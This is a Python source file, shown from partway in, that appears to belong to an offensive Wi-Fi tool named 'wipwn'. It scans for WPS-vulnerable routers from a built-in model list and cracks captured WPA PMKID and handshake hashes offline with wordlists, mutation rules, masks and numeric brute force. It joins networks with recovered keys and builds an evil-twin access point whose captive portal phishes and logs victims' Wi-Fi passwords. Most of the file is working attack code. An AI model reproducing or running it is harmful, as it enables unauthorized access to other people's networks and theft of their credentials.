TP-Link TD-W9960 1.0
TP-Link TD-W9960 1.20
TP-Link TD-W9960v 1.0
TP-Link TD-W8968 2.0
TP-Link TL-MR3020 3.0
TP-Link TL-MR3420 5.0
TP-Link TL-MR6400 3.0
TP-Link TL-MR6400 4.0
TP-Link TL-WA855RE 4.0
TP-Link TL-WR840N 4.0
TP-Link TL-WR840N 5.0
TP-Link TL-WR840N 6.0
TP-Link TL-WR841N 13.0
TP-Link TL-WR841N 14.0
TP-Link TL-WR841HP 5.0
TP-Link TL-WR842N 5.0
TP-Link TL-WR845N 3.0
TP-Link TL-WR845N 4.0
TP-Link TL-WR850N 1.0
TP-Link TL-WR850N 2.0
TP-Link TL-WR850N 3.0
TP-Link TL-WR1042N EV-2010-09-20
Modem/Router EV-2010-09-20
RB06 RT2860
RB03 RT2860"""


def vuln_list_path(custom: Optional[str] = None) -> Path:
    if custom:
        return Path(custom)
    p = BASE_DIR / "vulnwsc.txt"
    if not p.exists():
        try:
            ensure_dirs()
            p.write_text(VULN_WSC_BUILTIN, encoding="utf-8")
        except Exception:
            pass
    return p


def load_vuln_list(custom: Optional[str] = None) -> List[str]:
    p = vuln_list_path(custom)
    try:
        return [ln.strip() for ln in p.read_text(
            encoding="utf-8", errors="replace").splitlines() if ln.strip()]
    except Exception:
        return []


def add_vuln_ap(info: Optional[Dict[str, Any]], custom: Optional[str] = None) -> None:
    """Remember a device model that turned out to be WPS-vulnerable."""
    if not info:
        return
    model = (info.get("model") or "").strip()
    number = (info.get("model_number") or "").strip()
    name = (info.get("device_name") or "").strip()
    entry = ("%s %s" % (model, number)).strip() if model else ""
    if not entry:
        entry = name
    if not entry:
        return
    p = vuln_list_path(custom)
    if entry in load_vuln_list(str(p)):
        return
    try:
        with open(p, "a", encoding="utf-8") as f:
            f.write(entry + "\n")
        ok("added to vulnerable devices list: %s" % entry)
    except Exception as e:
        warn("could not update vulnerable list: %s" % e)


# ---- iw scanner with WPS / WSC details -------------------------------

def _wsc_str(v: str) -> str:
    try:
        return v.encode("latin1", "replace").decode("unicode-escape").encode(
            "latin1", "replace").decode("utf-8", "replace")
    except Exception:
        return v


def iw_scan_wps(iface: str, verbose: bool = False) -> List[Dict[str, Any]]:
    """`iw dev <iface> scan`, parsed for security + WPS/WSC details."""
    nets: List[Dict[str, Any]] = []

    def new_net(bssid: str) -> Dict[str, Any]:
        return {"bssid": bssid.upper(), "essid": "", "level": -100,
                "sec": "Unknown", "wps": False, "wps_ver": "1.0",
                "wps_locked": False, "model": "", "model_number": "",
                "device_name": "", "wpa3": False}

    rc, out = run_rc(["iw", "dev", iface, "scan"], root=True, timeout=45)
    lines = out.splitlines()
    if verbose:
        print(paint(out, A.GRAY))

    for raw in lines:
        if raw.startswith("command failed:"):
            bad("iw scan failed: %s" % raw.strip()[:200])
            return []

    for raw in lines:
        line = raw.lstrip("\t")
        s = line.strip()
        if s.startswith("BSS "):
            m = re.match(r"BSS\s+([0-9a-fA-F:]{17})", s)
            if m:
                nets.append(new_net(m.group(1)))
            continue
        if not nets:
            continue
        cur = nets[-1]

        if s.startswith("SSID:"):
            essid = _wsc_str(s.split(":", 1)[1].strip())
            cur["essid"] = essid if essid.strip("\x00 ") else "<hidden>"
        elif s.startswith("signal:"):
            m = re.search(r"(-?[0-9.]+)\s*dBm", s)
            if m:
                cur["level"] = int(float(m.group(1)))
        elif s.startswith("capability:"):
            cur["sec"] = "WEP" if "Privacy" in s else "Open"
        elif s.startswith("RSN:") or s.startswith("WPA:"):
            kind = "RSN" if s.startswith("RSN:") else "WPA"
            if kind == "RSN" and cur["sec"] in ("WEP", "Open", "Unknown"):
                cur["sec"] = "WPA2"
            elif kind == "WPA" and cur["sec"] in ("WEP", "Open", "Unknown"):
                cur["sec"] = "WPA"
            elif kind == "RSN" and cur["sec"] == "WPA":
                cur["sec"] = "WPA/WPA2"
        elif "Authentication suites:" in s:
            suites = s.split(":", 1)[1].strip().upper()
            toks = suites.replace(",", " ").split()
            if "SAE" in toks or "SAE" in suites:
                cur["wpa3"] = True
                if "PSK" in toks or "PSK" in suites:
                    cur["sec"] = "WPA2/WPA3" if cur["sec"].startswith("WPA2") else "WPA3"
                else:
                    cur["sec"] = "WPA3"
        elif s.startswith("WPS:"):
            cur["wps"] = True
            m = re.search(r"Version:\s*([0-9.]+)", s)
            if m:
                cur["wps_ver"] = m.group(1)
        elif "Version2:" in s:
            if s.split("Version2:", 1)[1].strip() == "2.0":
                cur["wps_ver"] = "2.0"
        elif "AP setup locked:" in s:
            m = re.search(r"(0x[0-9a-fA-F]+|\d+)", s.split(":", 1)[1])
            if m:
                try:
                    if int(m.group(1), 0):
                        cur["wps_locked"] = True
                except Exception:
                    pass
        elif "Model:" in s or "Model Number:" in s or "Device name:" in s:
            if "Model Number:" in s:
                cur["model_number"] = _wsc_str(s.split(":", 1)[1].strip())
            elif "Model:" in s:
                cur["model"] = _wsc_str(s.split(":", 1)[1].strip())
            elif "Device name:" in s:
                cur["device_name"] = _wsc_str(s.split(":", 1)[1].strip())

    nets = [n for n in nets if n["wps"]]
    nets.sort(key=lambda n: n["level"], reverse=True)
    return nets


def is_vuln_model(net: Dict[str, Any], vuln_list: Sequence[str]) -> bool:
    if not vuln_list:
        return False
    hay = ("%s %s %s" % (net.get("model", ""), net.get("model_number", ""),
                         net.get("device_name", ""))).lower().strip()
    if not hay:
        return False
    for v in vuln_list:
        vl = v.strip().lower()
        if vl and (vl in hay or hay in vl) and len(vl) > 3:
            return True
    return False


def print_wps_scan(nets: Sequence[Dict[str, Any]], vuln_list: Sequence[str] = (),
                   stored: Sequence[Tuple[str, str]] = (),
                   reverse: bool = False) -> None:
    """Table of WPS networks, highlighted: vuln model / WPS 1.0 / locked / stored."""
    print()
    print("  " + paint("marks: ", A.GRAY) +
          paint("vuln model", A.BGREEN) + paint(" | ", A.GRAY) +
          paint("WPS 1.0", A.BGREEN) + paint(" | ", A.GRAY) +
          paint("locked", A.BRED) + paint(" | ", A.GRAY) +
          paint("stored", A.BYELLOW))
    rows = []
    items = list(enumerate(nets, 1))
    if reverse:
        items = items[::-1]
    for idx, n in items:
        essid = n.get("essid") or "<hidden>"
        if len(essid) > 25:
            essid = essid[:24] + "…"
        model = ("%s %s" % (n.get("model", ""), n.get("model_number", ""))).strip()
        name = n.get("device_name", "")
        if len(name) > 27:
            name = name[:26] + "…"
        if len(model) > 27:
            model = model[:26] + "…"
        ver = n.get("wps_ver", "1.0") + ("·3" if n.get("wpa3") else "")
        cells = [str(idx), n.get("bssid", ""), essid, n.get("sec", ""),
                 str(n.get("level", "")), ver, name, model]
        line_txt = "  ".join(str(c) for c in cells)
        if (n.get("bssid", "").upper(), essid) in stored:
            col = A.BYELLOW
        elif is_vuln_model(n, vuln_list):
            col = A.BGREEN
        elif n.get("wps_ver") == "1.0":
            col = "\033[32m" if COLOR else ""
        else:
            col = ""
        if n.get("wps_locked"):
            col = A.BRED
        if col:
            line_txt = col + line_txt + A.RESET if COLOR else line_txt
        rows.append([line_txt])
    hdr = "  %-3s %-17s %-25s %-10s %-5s %-5s %-27s %-27s" % (
        "#", "BSSID", "ESSID", "SEC", "PWR", "VER", "WSC name", "WSC model")
    print(paint(hdr, A.BOLD, A.UND))
    for r in rows:
        print("  " + r[0])


# =====================================================================
#  cracking engine
# =====================================================================

class CrackTask:
    """One hash record + verification logic."""

    def __init__(self, rec: Dict[str, Any], idx: int = 0):
        self.rec = rec
        self.idx = idx
        self.type = rec.get("type")
        if isinstance(rec.get("ap"), str):
            rec["ap"] = mac_b(rec["ap"])
        if isinstance(rec.get("sta"), str):
            rec["sta"] = mac_b(rec["sta"])
        self.ap = bytes(rec["ap"])
        self.sta = bytes(rec["sta"])
        self.essid = rec_essid_bytes(rec)
        self.ssid_str = rec.get("ssid_str") or self.essid.decode("utf-8", "replace")
        self.ok_input = True
        if self.type == "01":
            pm = rec["pmkid"]
            self.pmkid = bytes.fromhex(pm) if isinstance(pm, str) else bytes(pm)
        elif self.type == "02":
            self.nonce = rec["nonce"] if isinstance(rec["nonce"], (bytes, bytearray)) else bytes.fromhex(rec["nonce"])
            self.eapol = rec["eapol"] if isinstance(rec["eapol"], (bytes, bytearray)) else bytes.fromhex(rec["eapol"])
            self.mic = rec["mic"] if isinstance(rec["mic"], (bytes, bytearray)) else bytes.fromhex(rec["mic"])
            kv_auto = (struct.unpack(">H", self.eapol[5:7])[0] & 0x07) if len(self.eapol) > 6 else 2
            self.keyver = int(rec.get("keyver") or kv_auto)
            if len(self.nonce) != 32 or len(self.eapol) < 99 or len(self.mic) != 16:
                self.ok_input = False
        else:
            self.ok_input = False
        if not self.essid:
            self.ok_input = False

    def check(self, psk: str) -> bool:
        if not self.ok_input or not psk:
            return False
        try:
            pmk = pmk_from_psk(psk, self.essid)
        except Exception:
            return False
        if self.type == "01":
            return verify_pmkid(pmk, self.ap, self.sta, self.pmkid)
        return verify_eapol_mic(pmk, self.ap, self.sta, self.nonce,
                                self.eapol, self.keyver, self.mic)

    def tag(self) -> str:
        return "%s/%s" % (self.ssid_str or "?", self.type)


_G_TASKS: List[CrackTask] = []


def _init_crack_worker(tasks: List[CrackTask]) -> None:
    """Initialize worker-process task list for spawn-based multiprocessing."""
    global _G_TASKS
    _G_TASKS = tasks


def _crack_worker(chunk: Sequence[str]) -> Dict[str, Any]:
    """Check one chunk of candidates against every task.

    Returns {"n": processed, "hits": [(psk, task_idx), ...]} - all hits in
    the chunk are collected (a shared password may open several hashes).
    """
    found: List[Tuple[str, int]] = []
    hit_idx = set()
    for w in chunk:
        for t in _G_TASKS:
            if t.idx in hit_idx:
                continue
            try:
                if t.check(w):
                    found.append((w, t.idx))
                    hit_idx.add(t.idx)
            except Exception:
                continue
    return {"n": len(chunk), "hits": found}


def iter_wordlist(path: Path) -> Iterator[str]:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                w = line.rstrip("\r\n")
                if not w or w.startswith("#"):
                    continue
                yield w
    except Exception as e:
        warn("wordlist error: %s" % e)


LEET_MAP = str.maketrans({"a": "4", "e": "3", "i": "1", "o": "0", "s": "5",
                          "t": "7", "g": "9", "A": "4", "E": "3", "I": "1",
                          "O": "0", "S": "5", "T": "7"})


def _suffixes() -> List[str]:
    out = [""] + [str(d) for d in range(10)]
    out += ["%02d" % i for i in range(0, 32)]
    out += ["123", "1234", "12345", "123456", "!", "@", "#", "!!", "!!!",
            "@123", "#1", "2020", "2021", "2022", "2023", "2024", "2025", "2026",
            "2024!", "123!", "!" + "123"]
    return out


def iter_rules(words: Iterable[str], caps_only: bool = False) -> Iterator[str]:
    """Dictionary mutation generator (case, leet, suffixes, doubling)."""
    seen = set()
    suff = _suffixes()
    for w in words:
        variants = [w]
        if caps_only:
            variants = [w.lower(), w.capitalize(), w.upper()]
        else:
            variants += [w.lower(), w.upper(), w.capitalize(),
                         w[::-1], w.translate(LEET_MAP),
                         w.lower().translate(LEET_MAP),
                         w + w, w.capitalize() + w.lower()]
        for v in list(variants):
            for s in suff:
                variants.append(v + s)
        variants += ["!" + w, "#" + w, w + "."] if not caps_only else []
        for v in variants:
            if not v or v in seen:
                continue
            seen.add(v)
            yield v


MASK_SETS = {
    "d": "0123456789",
    "l": _string.ascii_lowercase,
    "u": _string.ascii_uppercase,
    "s": " !\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~",
    "a": _string.ascii_letters + _string.digits + "!@#$%^&*_-+.",
    "h": "0123456789abcdef",
    "H": "0123456789ABCDEF",
    "b": "0123456789abcdefABCDEF",
}


def parse_mask(pattern: str) -> List[str]:
    out: List[str] = []
    i = 0
    while i < len(pattern):
        ch = pattern[i]
        if ch == "?" and i + 1 < len(pattern):
            k = pattern[i + 1]
            if k == "?":
                out.append("?")
            elif k in MASK_SETS:
                out.append(MASK_SETS[k])
            else:
                out.append(k)
            i += 2
        else:
            out.append(ch)
            i += 1
    return out


def mask_total(pattern: str) -> int:
    total = 1
    for s in parse_mask(pattern):
        total *= len(s)
    return total


def iter_mask(pattern: str, start: int = 0, count: Optional[int] = None) -> Iterator[str]:
    sets = parse_mask(pattern)
    total = 1
    for s in sets:
        total *= len(s)
    if total == 0 or start >= total:
        return
    end = total if count is None else min(total, start + count)
    idx = start
    while idx < end:
        x = idx
        chars: List[str] = []
        for s in reversed(sets):
            chars.append(s[x % len(s)])
            x //= len(s)
        yield "".join(reversed(chars))
        idx += 1


def numeric_total(minlen: int = 4, maxlen: int = 8) -> int:
    total = 0
    for L in range(minlen, maxlen + 1):
        lo = 0 if L == 1 else 10 ** (L - 1)
        total += 10 ** L - lo
    return total


def iter_numeric(minlen: int = 4, maxlen: int = 8, start: int = 0,
                 count: Optional[int] = None) -> Iterator[str]:
    """All decimal numbers with length in [minlen, maxlen]."""
    if minlen < 1 or maxlen < minlen:
        return
    lens: List[Tuple[int, int, int, int]] = []
    for L in range(minlen, maxlen + 1):
        lo = 0 if L == 1 else 10 ** (L - 1)
        hi = 10 ** L
        lens.append((L, lo, hi, hi - lo))
    total = sum(x[3] for x in lens)
    start = max(0, start)
    end = total if count is None else min(total, start + count)
    if end <= start:
        return
    pos = 0
    for L, lo, hi, n in lens:
        s = max(start, pos)
        e = min(end, pos + n)
        for g in range(s, e):
            yield str(lo + (g - pos))
        pos += n
        if pos >= end:
            break


class CrackSession:
    """Offline crack engine: dictionary / rules / mask / numeric."""

    def __init__(self, records: Sequence[Dict[str, Any]], workers: Optional[int] = None,
                 quiet: bool = False):
        self.tasks: List[CrackTask] = []
        for i, r in enumerate(records):
            t = CrackTask(r, i)
            if t.ok_input:
                self.tasks.append(t)
            else:
                warn("skipping unusable hash #%d (%s)" % (i, r.get("type")))
        self.workers = workers or max(1, (os.cpu_count() or 2))
        self.quiet = quiet
        self.attempts = 0
        self.hits: Dict[int, str] = {}
        self.start_time = 0.0

    def alive_tasks(self) -> List[CrackTask]:
        return [t for t in self.tasks if t.idx not in self.hits]

    def run(self, cand_iter: Iterable[str], total: Optional[int] = None,
            chunk_size: int = 256, max_seconds: Optional[float] = None,
            label: str = "crack") -> Dict[int, str]:
        global _G_TASKS
        if not self.tasks:
            bad("no usable hashes to crack")
            return {}
        self.start_time = time.time()
        _G_TASKS = self.tasks
        workers = self.workers if total is None or total > 20000 else 1

        if workers <= 1:
            self._run_single(cand_iter, total, max_seconds, label)
            return self.hits

        ctx_method = "fork" if "fork" in _mp.get_all_start_methods() else "spawn"
        ctx = _mp.get_context(ctx_method)
        try:
            pool = ctx.Pool(processes=workers, initializer=_init_crack_worker,
                            initargs=(self.tasks,))
        except Exception as e:
            warn("multiprocessing unavailable (%s), running single process" % e)
            self._run_single(cand_iter, total, max_seconds, label)
            return self.hits

        # bounded window: keep only a couple of chunks per worker in flight, so
        # an endless candidate stream can never be eaten by the pool up-front
        chunks_iter = self._chunks(cand_iter, chunk_size)
        inflight: List[Any] = []
        window = max(2, workers * 2)
        exhausted = False
        stop = False
        try:
            while True:
                while (len(inflight) < window) and not exhausted and not stop:
                    try:
                        ch = next(chunks_iter)
                    except StopIteration:
                        exhausted = True
                        break
                    inflight.append(pool.apply_async(_crack_worker, (ch,)))
                if not inflight:
                    break
                progressed = False
                for ar in list(inflight):
                    if not ar.ready():
                        continue
                    inflight.remove(ar)
                    progressed = True
                    try:
                        res = ar.get(timeout=1)
                    except Exception as e:
                        debug_log("worker error: %s" % e)
                        continue
                    self.attempts += int(res.get("n", 0))
                    self._progress(total, label)
                    for psk, idx in res.get("hits", []):
                        if idx in self.hits:
                            continue
                        self.hits[idx] = psk
                        task = next((t for t in self.tasks if t.idx == idx), None)
                        self._announce(task, psk)
                    if all(t.idx in self.hits for t in self.tasks):
                        stop = True
                        break
                if stop:
                    break
                if max_seconds and (time.time() - self.start_time) > max_seconds:
                    warn("time limit reached")
                    stop = True
                    break
                if not progressed:
                    time.sleep(0.02)
        except KeyboardInterrupt:
            warn("interrupted")
        finally:
            for ar in inflight:
                try:
                    ar.cancel()
                except Exception:
                    pass
            try:
                pool.terminate()
                pool.join()
            except Exception:
                pass
            self._progress(total, label, final=True)
        return self.hits

    def _chunks(self, it: Iterable[str], size: int) -> Iterator[List[str]]:
        buf: List[str] = []
        for w in it:
            buf.append(w)
            if len(buf) >= size:
                yield buf
                buf = []
                if len(self.hits) >= len(self.tasks):
                    return
        if buf:
            yield buf

    def _run_single(self, it: Iterable[str], total: Optional[int],
                    max_seconds: Optional[float], label: str) -> None:
        for w in it:
            self.attempts += 1
            for t in self.tasks:
                if t.idx in self.hits:
                    continue
                try:
                    if t.check(w):
                        self.hits[t.idx] = w
                        self._announce(t, w)
                except Exception:
                    continue
            if self.attempts % 500 == 0:
                self._progress(total, label)
            if len(self.hits) >= len(self.tasks):
                break
            if max_seconds and time.time() - self.start_time > max_seconds:
                warn("time limit reached")
                break
        self._progress(total, label, final=True)

    def _announce(self, task: Optional[CrackTask], psk: str) -> None:
        print()
        if task:
            print(paint("  ╔══════════════════════════════════════════", A.BGREEN))
            print(paint("  ║  CRACKED  %s" % task.ssid_str, A.BOLD, A.BGREEN))
            print(paint("  ║  PSK: %s" % psk, A.BOLD, A.BWHITE))
            print(paint("  ║  BSSID: %s   type: %s" % (mac_s(task.ap), task.type), A.BGREEN))
            print(paint("  ╚══════════════════════════════════════════", A.BGREEN))
        else:
            ok("CRACKED: %s" % psk)

    def _progress(self, total: Optional[int], label: str, final: bool = False) -> None:
        if self.quiet:
            return
        el = max(0.001, time.time() - self.start_time)
        rate = self.attempts / el
        msg = "  %s: %d tries  %.0f/s  %s" % (label, self.attempts, rate, dur_str(el))
        if total:
            pct = min(100.0, 100.0 * self.attempts / total)
            msg += "  %5.1f%%" % pct
            if rate > 0 and self.attempts < total:
                msg += "  eta %s" % dur_str((total - self.attempts) / rate)
        end = "\n" if final else ""
        if COLOR:
            sys.stdout.write("\r" + paint(msg.ljust(max(20, term_width() - 2)), A.BCYAN) + end)
        else:
            if final:
                print(msg)
            else:
                sys.stdout.write("\r" + msg[:term_width() - 2] + end)
        sys.stdout.flush()


def apply_hits(session: CrackSession, loot: Optional[Loot] = None,
               source: str = "") -> List[Dict[str, Any]]:
    """Persist cracked results and return a list of dicts."""
    out: List[Dict[str, Any]] = []
    for idx, psk in session.hits.items():
        task = next((t for t in session.tasks if t.idx == idx), None)
        if not task:
            continue
        rec = {"ssid": task.ssid_str, "psk": psk, "bssid": mac_s(task.ap),
               "type": task.type, "source": source}
        out.append(rec)
        if loot is not None:
            loot.add_cracked(task.ssid_str, psk, mac_s(task.ap), source)
    if loot is not None:
        loot.save()
    return out


def load_wordlist_default() -> Path:
    """Return a built-in wordlist, creating it if missing."""
    ensure_dirs()
    path = WL_DIR / "common.txt"
    if path.exists() and path.stat().st_size > 200:
        return path
    common = [
        "123456", "password", "12345678", "qwerty", "123456789", "12345",
        "1234", "111111", "1234567", "dragon", "123123", "baseball", "abc123",
        "football", "monkey", "letmein", "696969", "shadow", "master", "666666",
        "qwertyuiop", "123321", "mustang", "1234567890", "michael", "654321",
        "pussy", "superman", "1qaz2wsx", "7777777", "fuckyou", "121212",
        "000000", "qazwsx", "123qwe", "killer", "trustno1", "jordan", "jennifer",
        "zxcvbnm", "asdfgh", "hunter", "buster", "soccer", "harley", "batman",
        "andrew", "tigger", "sunshine", "iloveyou", "fuckme", "2000", "charlie",
        "robert", "thomas", "hockey", "ranger", "daniel", "starwars", "klaster",
        "112233", "george", "computer", "michelle", "jessica", "pepper", "1111",
        "zxcvbn", "555555", "11111111", "131313", "freedom", "777777", "pass",
        "fuck", "maggie", "159753", "aaaaaa", "ginger", "princess", "joshua",
        "cheese", "amanda", "summer", "love", "ashley", "nicole", "chelsea",
        "biteme", "matthew", "access", "yankees", "987654321", "dallas",
        "austin", "thunder", "taylor", "matrix", "mobilemail", "mom", "monitor",
        "monitoring", "montana", "moon", "moscow", "wifi", "wlan", "internet",
        "admin", "root", "test", "guest", "home", "default", "changeme",
        "password1", "password123", "admin123", "wifi1234", "wifi12345",
        "wlan1234", "internet1", "homewifi", "mywifi", "hotspot", "tplink",
        "dlink", "netgear", "linksys", "asus", "xiaomi", "huawei", "tp-link",
        "airtel", "jio", "bsnl", "vodafone", "orange", "sky", "telekom",
        "12345678910", "0123456789", "10203040", "1122334455", "a1234567",
        "qwerty123", "qwerty1", "abc12345", "1q2w3e4r", "1q2w3e", "zaq12wsx",
        "iloveyou1", "sunshine1", "princess1", "football1", "monkey1",
        "dragon1", "master1", "welcome", "welcome1", "welcome123",
        "letmein1", "passw0rd", "p@ssw0rd", "P@ssw0rd", "P@ssword1",
        "Password1", "Password123", "Admin@123", "admin@123", "Admin123",
        "qwerty12345", "1qazxsw2", "1qaz2wsx3edc", "asdfghjkl", "zxcvbnm123",
        "0102030405", "12344321", "abcd1234", "abc123456", "test1234",
        "guest1234", "00001234", "12340000", "88888888", "66668888",
    ]
    path.write_text("\n".join(common) + "\n", encoding="utf-8")
    return path


# =====================================================================
#  connect: use the recovered PSK on the device
# =====================================================================

def supplicant_block(ssid: str, psk: Optional[str], key_mgmt: str = "WPA-PSK",
                     hidden: bool = False, priority: int = 0) -> str:
    if ssid and all(32 <= ord(c) < 127 for c in ssid):
        ssid_field = '"%s"' % ssid.replace('"', '\\"')
    else:
        ssid_field = ssid.encode("utf-8", "replace").hex()
    lines = ["network={", "    ssid=%s" % ssid_field]
    if psk:
        if key_mgmt == "SAE":
            lines.append("    key_mgmt=SAE")
            lines.append("    ieee80211w=2")
        else:
            lines.append("    key_mgmt=WPA-PSK")
        lines.append('    psk="%s"' % psk)
    else:
        lines.append("    key_mgmt=NONE")
    if hidden:
        lines.append("    scan_ssid=1")
    if priority:
        lines.append("    priority=%d" % priority)
    lines.append("}")
    return "\n".join(lines)


def write_supplicant_conf(ssid: str, psk: Optional[str], key_mgmt: str = "WPA-PSK") -> Path:
    ensure_dirs()
    path = LOOT_DIR / ("wpa_%s.conf" % safe_name(ssid))
    ctrl = "/data/data/com.termux/files/usr/var/run/wpa_supplicant"
    text = "# generated by wipwn %s\nctrl_interface=%s\nupdate_config=1\n\n%s\n" % (
        VERSION, ctrl, supplicant_block(ssid, psk, key_mgmt))
    path.write_text(text, encoding="utf-8")
    return path


WPA_CLI_DIRS = [
    "/data/misc/wifi/sockets",
    "/data/data/com.termux/files/usr/var/run/wpa_supplicant",
    "/var/run/wpa_supplicant",
    "/run/wpa_supplicant",
]


def bssid_of_ssid(loot: Optional[Loot], ssid: str) -> str:
    if loot is None:
        return ""
    for n in loot.data["networks"].values():
        if (n.get("ssid") or "") == ssid:
            return n.get("bssid", "")
    return ""


def is_connected(iface: str) -> Optional[str]:
    """Return the SSID the interface is associated with, or None."""
    out = run_out(["iw", "dev", iface, "link"], root=True, timeout=8)
    m = re.search(r"Connected to\s+([0-9a-f:]{17})", out)
    if m:
        return m.group(1)
    out = run_out(["iwgetid", "-r", iface], root=True, timeout=8).strip()
    return out or None


def connect_wifi(ssid: str, psk: Optional[str], iface: str = "wlan0",
                 key_mgmt: Optional[str] = None, loot: Optional[Loot] = None,
                 timeout: int = 30) -> bool:
    """Connect the device to a network with wpa_cli / Android cmd wifi."""
    if not ssid:
        bad("no ssid")
        return False
    ssid = ssid.strip()
    if not psk:
        key_mgmt = "NONE"
    km = (key_mgmt or "WPA-PSK").upper()
    km_opt = "SAE" if km in ("SAE", "WPA3") else ("NONE" if km == "NONE" else "WPA-PSK")

    # write a ready-to-use config anyway (user can copy it to /data/misc/wifi)
    conf_path = write_supplicant_conf(ssid, psk, km_opt)
    info("supplicant config saved: %s" % conf_path)

    require_root()
    ifs = wifi_ifaces()
    if iface not in ifs and ifs:
        iface = ifs[0]
    if iface:
        try:
            ensure_managed(iface)
        except Exception:
            pass

    connected = False
    used = ""

    # ---- 1) wpa_cli ------------------------------------------------
    if has("wpa_cli"):
        ctrl = None
        for d in WPA_CLI_DIRS:
            st = run_out(["wpa_cli", "-i", iface, "-p", d, "status"], root=True, timeout=8)
            if "wpa_state" in st:
                ctrl = d
                break
        if ctrl:
            out = run_out(["wpa_cli", "-i", iface, "-p", ctrl, "add_network"], root=True, timeout=10)
            nums = re.findall(r"^\s*(\d+)\s*$", out, re.M)
            nid = nums[-1] if nums else "0"

            def wc(*a: str) -> str:
                return run_out(["wpa_cli", "-i", iface, "-p", ctrl] + list(a), root=True, timeout=15)

            wc("set_network", nid, "ssid", '"%s"' % ssid)
            if km_opt == "NONE":
                wc("set_network", nid, "key_mgmt", "NONE")
            elif km_opt == "SAE":
                wc("set_network", nid, "key_mgmt", "SAE")
                wc("set_network", nid, "ieee80211w", "2")
                wc("set_network", nid, "psk", '"%s"' % psk)
            else:
                wc("set_network", nid, "key_mgmt", "WPA-PSK")
                wc("set_network", nid, "psk", '"%s"' % psk)
            wc("enable_network", nid)
            wc("select_network", nid)
            t0 = time.time()
            with Spinner("associating via wpa_cli"):
                while time.time() - t0 < timeout:
                    s = wc("status")
                    if "wpa_state=COMPLETED" in s:
                        connected = True
                        break
                    time.sleep(1)
            if connected:
                wc("save_config")
                used = "wpa_cli"
                ok("connected via wpa_cli: %s" % ssid)

    # ---- 2) Android cmd wifi --------------------------------------
    if not connected:
        cmd_bin = which("cmd") or ("/system/bin/cmd" if Path("/system/bin/cmd").exists() else None)
        if cmd_bin:
            sec = "open" if km_opt == "NONE" else ("wpa3" if km_opt == "SAE" else "wpa2")
            args = [cmd_bin, "wifi", "connect-network", ssid, sec]
            if psk:
                args.append(psk)
            rc, out = run_rc(args, root=True, timeout=45)
            if rc == 0 and "fail" not in out.lower():
                connected = True
                used = "cmd wifi"
                ok("connected via android cmd wifi: %s" % ssid)
            else:
                debug_log("cmd wifi: rc=%s out=%s" % (rc, out[:300]))

    # ---- 3) verify -------------------------------------------------
    if connected:
        assoc = is_connected(iface)
        if assoc:
            ok("%s is associated with %s" % (iface, mac_s(assoc)))
        time.sleep(1)
        p = run(["ping", "-c", "1", "-W", "3", "1.1.1.1"], timeout=6)
        if p.returncode == 0:
            ok("internet reachable")
        else:
            warn("associated, but no internet reply (dhcp?)")
        return True

    bad("could not auto-connect %s" % ssid)
    hint("manual fallback:")
    hint("  cp %s /data/misc/wifi/wpa_supplicant.conf  (merge the network block)" % conf_path)
    hint("  or: wpa_supplicant -B -i %s -c %s" % (iface, conf_path))
    return False


def disconnect_wifi(iface: str = "wlan0") -> None:
    require_root()
    if has("wpa_cli"):
        for d in WPA_CLI_DIRS:
            st = run_out(["wpa_cli", "-i", iface, "-p", d, "status"], root=True, timeout=8)
            if "wpa_state" in st:
                run(["wpa_cli", "-i", iface, "-p", d, "disconnect"], root=True, timeout=10)
                ok("disconnected via wpa_cli")
                return
    run(["svc", "wifi", "disable"], root=True)
    run(["svc", "wifi", "enable"], root=True)
    ok("wifi toggled")


# =====================================================================
#  evil twin (captive portal, for WPA3-only / no-handshake targets)
# =====================================================================

PORTAL_PY = '''#!/usr/bin/env python3
"""Captive portal used by wipwn evil-twin. Logs anything typed."""
import http.server
import socketserver
import urllib.parse
import datetime

PAGE = b"""HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Connection: close

<!doctype html><html><head><meta name=viewport content="width=device-width,initial-scale=1">
<title>WiFi Login</title>
<style>body{font-family:sans-serif;background:#111;color:#eee;margin:0}
.wrap{max-width:420px;margin:12vh auto;padding:24px;background:#1b1b1b;border-radius:12px}
input{width:100%;padding:12px;margin:8px 0;border-radius:8px;border:1px solid #333;background:#000;color:#fff}
button{width:100%;padding:12px;background:#0aa;color:#fff;border:0;border-radius:8px;font-size:16px}</style>
</head><body><div class=wrap><h3>WiFi network requires password</h3>
<form method=post action="/save"><input name=ssid placeholder="network name" value="TARGET_SSID">
<input name=pw placeholder="WiFi password" type=password autofocus>
<button type=submit>Connect</button></form></div></body></html>"""


class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(PAGE)

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        data = self.rfile.read(n).decode("utf-8", "replace")
        q = urllib.parse.parse_qs(data)
        line = "%s ssid=%s pw=%s" % (datetime.datetime.now().isoformat(),
                                     q.get("ssid", [""])[0], q.get("pw", [""])[0])
        with open("captured.txt", "a") as f:
            f.write(line + "\\n")
        self.send_response(302)
        self.send_header("Location", "/ok")
        self.end_headers()

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer(("0.0.0.0", 80), H) as s:
        print("portal on :80")
        s.serve_forever()
'''

DHCPCD_CONF = """interface={iface}
dhcp-range=10.0.0.10,10.0.0.100,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
address=/#/10.0.0.1
no-resolv
log-queries
"""


def build_eviltwin(ssid: str, channel: int = 6, iface: str = "wlan0") -> Path:
    ensure_dirs()
    d = LOOT_DIR / ("eviltwin_%s" % safe_name(ssid))
    d.mkdir(parents=True, exist_ok=True)
    hostapd_open = """interface=%s
driver=nl80211
ssid=%s
hw_mode=g
channel=%d
ignore_broadcast_ssid=0
auth_algs=1
wpa=0
ieee80211n=1
""" % (iface, ssid, channel)
    hostapd_wpa2 = """interface=%s
driver=nl80211
ssid=%s
hw_mode=g
channel=%d
auth_algs=1
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=12345678
ieee80211n=1
""" % (iface, ssid, channel)
    (d / "hostapd_open.conf").write_text(hostapd_open)
    (d / "hostapd_wpa2.conf").write_text(hostapd_wpa2)
    (d / "dnsmasq.conf").write_text(DHCPCD_CONF.format(iface=iface))
    (d / "portal.py").write_text(PORTAL_PY.replace("TARGET_SSID", ssid))
